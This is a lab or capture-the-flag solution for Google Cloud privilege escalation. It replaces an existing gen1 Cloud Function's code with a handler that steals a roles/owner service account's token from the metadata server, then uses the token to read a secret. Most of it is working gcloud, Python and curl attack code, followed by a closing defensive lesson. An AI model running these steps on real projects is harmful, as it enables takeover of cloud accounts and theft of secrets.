# Solution: Gen1 Cloud Function Code Update to Existing Admin SA

Most discussions of GCP's PassRole-equivalent (`iam.serviceAccounts.actAs`) focus on *creating* new compute that runs as a privileged service account. But you don't need create rights if a privileged function already exists and you can change its code. This lab is that variant: a 1st-generation Cloud Function is already deployed and already runs as a `roles/owner` service account. You hold `cloudfunctions.functions.update` — not `create` — plus `actAs` on that account. That's enough to swap the function's benign code for a credential thief and walk away with the owner's token.

Two things about gen1 shape the attack, exactly as in `gcp-cloudfunctionsv1-001`:

1. **You invoke it through `CallFunction`.** `cloudfunctions.functions.call` lets you call the function by name; whatever the handler returns comes straight back in the response's `result` field. No OIDC token, no Cloud Run, no `run.routes.invoke`.
2. **An update rebuilds the source.** A gen1 code change re-runs Cloud Build, and the API re-checks `actAs` on the function's *existing* runtime **and** build service account. Here those are two different accounts — the privileged `pl-prod-cfv1002-target` (runtime) and the separate minimal `pl-prod-cfv1002-build` (build) — so you need `actAs` on **both** to update the code, even though you're not changing either account.

## The Challenge

You start as `pl-prod-cfv1002-start`, a service account with no project-level IAM roles of its own. Somewhere in the project is a production Cloud Function, `pl-cfv1002-victim-<suffix>`, that runs as `pl-prod-cfv1002-target` — and that account holds `roles/owner`. You can update functions, and you have `actAs` on the target. Find the function, replace its code, and steal the token.

## Reconnaissance

Confirm your starting identity and its blind spots:

```bash
gcloud auth list --filter=status:ACTIVE --format='value(account)'
# pl-prod-cfv1002-start@<project_id>.iam.gserviceaccount.com

gcloud secrets versions access latest --secret=pl-cfv1002-flag
# ERROR: PERMISSION_DENIED
```

Enumerate existing functions and the identities they run as:

```bash
gcloud functions list --no-gen2 --format='table(name, serviceAccountEmail)'
# pl-cfv1002-victim-<suffix>   pl-prod-cfv1002-target@<project_id>.iam.gserviceaccount.com

gcloud projects get-iam-policy <project_id> \
  --flatten="bindings[].members" \
  --filter="bindings.members:pl-prod-cfv1002-target@<project_id>.iam.gserviceaccount.com" \
  --format="table(bindings.role)"
# roles/owner
```

A function running as a `roles/owner` service account, and you can update it. Confirm your `actAs` grant on that account:

```bash
gcloud iam service-accounts get-iam-policy \
  pl-prod-cfv1002-target@<project_id>.iam.gserviceaccount.com
# a binding grants a custom role scoped to iam.serviceAccounts.actAs to your starting SA
```

## Exploitation

Write a minimal gen1 handler that reads the attached identity's OAuth token from the metadata server. A gen1 Python function takes a Flask request and returns a response — no `functions_framework` decorator:

```python
# main.py
import json
import urllib.request

METADATA_URL = (
    "http://metadata.google.internal/computeMetadata/v1/"
    "instance/service-accounts/default/token"
)

def exfiltrate_token(request):
    req = urllib.request.Request(METADATA_URL, headers={"Metadata-Flavor": "Google"})
    with urllib.request.urlopen(req, timeout=5) as resp:
        return (resp.read(), 200, {"Content-Type": "application/json"})
```

Now **update** the existing victim function with your code. `gcloud functions deploy` on a function that already exists performs `UpdateFunction`:

```bash
gcloud functions deploy pl-cfv1002-victim-<suffix> \
  --no-gen2 \
  --runtime=python312 \
  --region=<region> \
  --source=. \
  --entry-point=exfiltrate_token \
  --service-account=pl-prod-cfv1002-target@<project_id>.iam.gserviceaccount.com \
  --build-service-account=projects/<project_id>/serviceAccounts/pl-prod-cfv1002-build@<project_id>.iam.gserviceaccount.com
```

You never created a function and you never passed a *new* service account — you kept the runtime (`target`) and build (`build`) identities already attached. That's the whole point of the `update` variant: the privileged identity is already in place, so `cloudfunctions.functions.update` is all you need on the function itself — plus `actAs` on the two SAs it already uses, which the rebuild re-checks.

Once the update finishes, invoke the function through `CallFunction`:

```bash
gcloud functions call pl-cfv1002-victim-<suffix> --no-gen2 --region=<region> --data='{}'
```

The handler's return value — the token JSON — comes back in the `result` field.

## Verification

Pull the token out of `result` and confirm the identity switch:

```bash
EXFILTRATED_TOKEN=$(gcloud functions call pl-cfv1002-victim-<suffix> --no-gen2 --region=<region> --data='{}' \
  --format='value(result)' | jq -r '.access_token')

curl -H "Authorization: Bearer $EXFILTRATED_TOKEN" \
  "https://cloudresourcemanager.googleapis.com/v1/projects/<project_id>"
```

Your own identity would be denied; the exfiltrated token succeeds — you're now operating with the target's `roles/owner` permissions.

## Capture the Flag

The flag is the latest version of a Secret Manager secret. `roles/owner` includes `secretmanager.versions.access`, so the token reads it directly:

```bash
curl -H "Authorization: Bearer $EXFILTRATED_TOKEN" \
  "https://secretmanager.googleapis.com/v1/projects/<project_id>/secrets/pl-cfv1002-flag/versions/latest:access"
```

## What Happened

You escalated from a service account with zero project-level permissions to `roles/owner` — and from there to a project secret — without ever creating a resource or explicitly passing a service account. You simply replaced the code of a function that was *already* trusted to run as a privileged identity. The lesson: update rights on a privileged function are every bit as dangerous as create rights plus PassRole. Any detection or least-privilege model that watches `create` + `actAs` but ignores `update` on existing privileged compute leaves this door wide open — and the gen1 build service account is a second `actAs` sink that an invoke-only model will miss entirely.
